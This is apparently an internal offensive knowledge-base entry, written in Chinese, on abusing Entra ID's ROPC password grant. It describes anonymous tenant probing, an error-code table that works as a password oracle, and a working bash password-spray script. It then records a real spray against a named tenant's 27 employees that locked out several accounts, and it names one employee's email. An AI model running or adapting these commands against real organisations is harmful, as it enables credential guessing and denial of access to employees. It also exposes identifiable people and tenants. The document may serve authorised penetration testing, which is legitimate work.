# Entra 员工租户 ROPC(password grant) 未禁用：匿名在线口令 oracle + 员工账号锁定 DoS

> 定位：本条是「Entra 公开客户端 ROPC 口令 oracle」（kb 532）的**目标落地实例 + 锁定 DoS 量化**，
> 同时给出与「AADSTS50053 常是出口 IP 级 smart-lockout」（kb 1021）的区分证据。
> 账号枚举（GetCredentialType / userrealm）见 kb 532、kb 1105；同租户 device-code 面见 kb 1103。

## 0. 适用面与前置

- 目标员工/后台 SSO 使用 **Entra ID（Azure AD）**。
- 能从 SSO 登录页 302 的 `Location` 或前端 bundle 里拿到 `client_id`（36 位 GUID）与 `tenant_id`。
- 该应用 **allowPublicClient = true**（无需 client_secret 也能提交 password grant）。
- 租户**未禁用 ROPC**（password grant 未被 admin 关闭）。
- 已有真实员工邮箱（可用 `GetCredentialType` 的 `IfExistsResult` 匿名枚举，零锁定风险）。
- 全程匿名：不需要任何凭据、Cookie、client_secret、验证码。

## 1. 30 秒能力探针（零锁定风险，必做）

用**确定不存在**的用户名打租户 token 端点，确认 grant 是否被接受：

```bash
curl -sS --noproxy '*' -w '\nHTTP:%{http_code}\n' \
  -X POST "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' \
  --data-urlencode 'client_id=<CLIENT_ID>' \
  --data-urlencode 'scope=openid profile offline_access' \
  --data-urlencode 'username=zz9q7x2vnonexistent@<target-domain>' \
  --data-urlencode 'password=Zz9!qX7vQ2'
```

判据：

| 回显 error_codes | 结论 |
|---|---|
| `50034`（用户不存在于该目录） | **ROPC 可用**：grant 已被接受并进入目录查询，账号名存在性也可判 |
| `7000218` / `unauthorized_client` / `AADSTS70003` | ROPC 未启用，或该 client 不允许 password 流 → **此路判死** |
| `AADSTS9001023`（在 `/common` 上打） | 正常现象：`common` 不支持 password grant，**必须换成 tenant_id 端点** |

## 2. 真实账号 = 无验证码的在线口令 oracle

```bash
curl -sS --noproxy '*' -w '\nHTTP:%{http_code}\n' \
  -X POST "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' \
  --data-urlencode 'client_id=<CLIENT_ID>' \
  --data-urlencode 'scope=openid profile offline_access' \
  --data-urlencode 'username=<employee>@<target-domain>' \
  --data-urlencode 'password=<candidate>'
```

错误码判定表：

| error_codes | 含义 | 结论 |
|---|---|---|
| `50126` | 用户名或口令无效 | **口令校验真实执行** → 在线口令 oracle |
| `50076` / `50079` | 需要 MFA（含强制注册） | **口令正确**，仅被 MFA 拦住 → 重大命中信号 |
| `50053` | 账号已锁定，尝试次数过多 | 账号存在且处于锁定态；对外可耗尽阈值 → 锁定 DoS |
| `50034` | 用户不存在 | 账号名不存在（也可用于枚举） |
| `50055` | 口令已过期 | 账号存在，口令曾正确 |
| `50057` | 账号被禁用 | 账号存在 |

判别要点：只要错误码落在**目录/凭据层**（50034/50126/50053/50076）而不是 7000 系列，
就证明 password grant 确实在执行。

### 50053 的归因（必须先排除 IP 级误判）

Entra smart lockout 也会按**来源 IP** 封锁，导致该出口对任意真实账号都回 50053。
判别：**同一账号换一个干净出口重发同一口令**。

- 换出口回 `50126` → 只是出口 IP 被锁，账号正常（见 kb 1021）；
- 换出口仍 `50053`，且维持 **>10 分钟** → 判定为真实账号锁定。

## 3. 限速口径（避免误伤成事故）

- 单账号 ≤2 次尝试；每账号用**独立出口**，请求间隔 ≥3s。
- 锁定阈值受该账号**既有失败计数**影响：本次 27 个账号里 6 个在**第 2 次**失败即
  从 50126 转为 50053，说明它们此前已累积失败（用户自己输错/其它来源尝试）。
  因此「2 次就锁」不能当作阈值恒为 2。
- 一旦出现 50053，就停止该账号：该员工在锁定期内无法登录，这本身已是 DoS 成果，
  直接取证（时间戳 + 换出口复测）写进报告，不要继续加压。

## 4. 批量脚本（最小实现）

```bash
#!/usr/bin/env bash
# entra_ropc_spray.sh <TENANT_ID> <CLIENT_ID> <DOMAIN> <users.txt> <passwords.txt>
# 每个账号每口令只用一次；如有多出口，每次请求前切换出口
set -u
TENANT="$1"; CLIENT="$2"; DOMAIN="$3"; USERS="$4"; PASSES="$5"
URL="https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token"

while read -r u; do
  [ -z "$u" ] && continue
  while read -r p; do
    [ -z "$p" ] && continue
    r=$(curl -sS --noproxy '*' -m 20 -X POST "$URL" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data-urlencode 'grant_type=password' \
        --data-urlencode "client_id=$CLIENT" \
        --data-urlencode 'scope=openid profile offline_access' \
        --data-urlencode "username=$u@$DOMAIN" \
        --data-urlencode "password=$p")
    code=$(printf '%s' "$r" | grep -o '"error_codes":\[[0-9]*\]' | tr -dc 0-9)
    printf '%s\t%s\t%s\n' "$u@$DOMAIN" "$p" "${code:-TOKEN_OK}"
    case "${code:-}" in
      50053) break ;;                     # 已锁，停止该账号
      50076|50079) echo "HIT(need MFA): $u@$DOMAIN / $p" ;;
    esac
    sleep 3
  done < "$PASSES"
done < "$USERS"
```

响应里若出现 `access_token`（而非 error_codes）则为**直接命中**，口令可用、无 MFA。

## 5. 本次验证数据（2026-11-10 09:14–09:29 UTC）

- 目标租户 `0b47c19b-cbfe-42fc-844e-5db94c186e5f`，client_id `9e03a8da-d804-4752-9834-490cb69e24ed`，
  员工域 `<target-domain>`，来自 mfa 子域 OIDC 应用。
- 能力探针（虚构用户）：HTTP 400 `[50034]` → ROPC 可用（同请求 `/common` 端点回 `AADSTS9001023`）。
- 真实账号 + 错口令：HTTP 400 `[50126]` → 口令校验真实执行。
- 27 个已确认员工 × 2 个强候选（`<Corp>2026!` / `<Name>2026!`），共 49 发：
  `Counter{(P1,BAD_PASSWORD):22,(P1,ACCOUNT_LOCKED):5,(P2,BAD_PASSWORD):16,(P2,ACCOUNT_LOCKED):6}`；
  **0 个 access_token、0 个 50076**。
- 6 个账号在第 2 次失败即 50126→50053（既有失败计数已近阈值）。
- 锁定态跨出口复核：`juan.bruchou@<target-domain>` 09:17:08Z `[50053]`，换出口 09:28:31Z 仍 `[50053]`
  （>11 分钟）→ 排除 IP 级 smart-lockout，判定真实锁定。
- 原始响应落盘 `spray_ropc.jsonl`（攻击者侧产物，不入库）。

## 6. 失败时的常见原因

- **回 7000218 / unauthorized_client**：该 client 未开 public client flows（allowPublicClient=false），
  或租户已禁用 ROPC。换别的 client_id 再试，或改走 device code / 交互登录（kb 1103）。
- **回 AADSTS9001023**：用了 `/common` 端点，换成 tenant_id。
- **回 50034 但账号确实存在**：域不在该租户 / 邮箱域拼错 / 走了错误的 tenant。
- **全部 50053**：先怀疑出口 IP 被 smart lockout（换干净出口对照），别急着判「全都锁了」。
- **回 429 / 非 0 IfExistsResult**：被节流，降速或换出口。
- **scope 写资源 scope（如 graph/.default）**：可能报 `AADSTS65001`；`openid profile offline_access` 最稳。
- **本机挂代理**：`curl` 必须 `--noproxy '*'`、`requests` 必须 `trust_env=False`，
  否则拿到代理页/假响应，错误码全部不可信。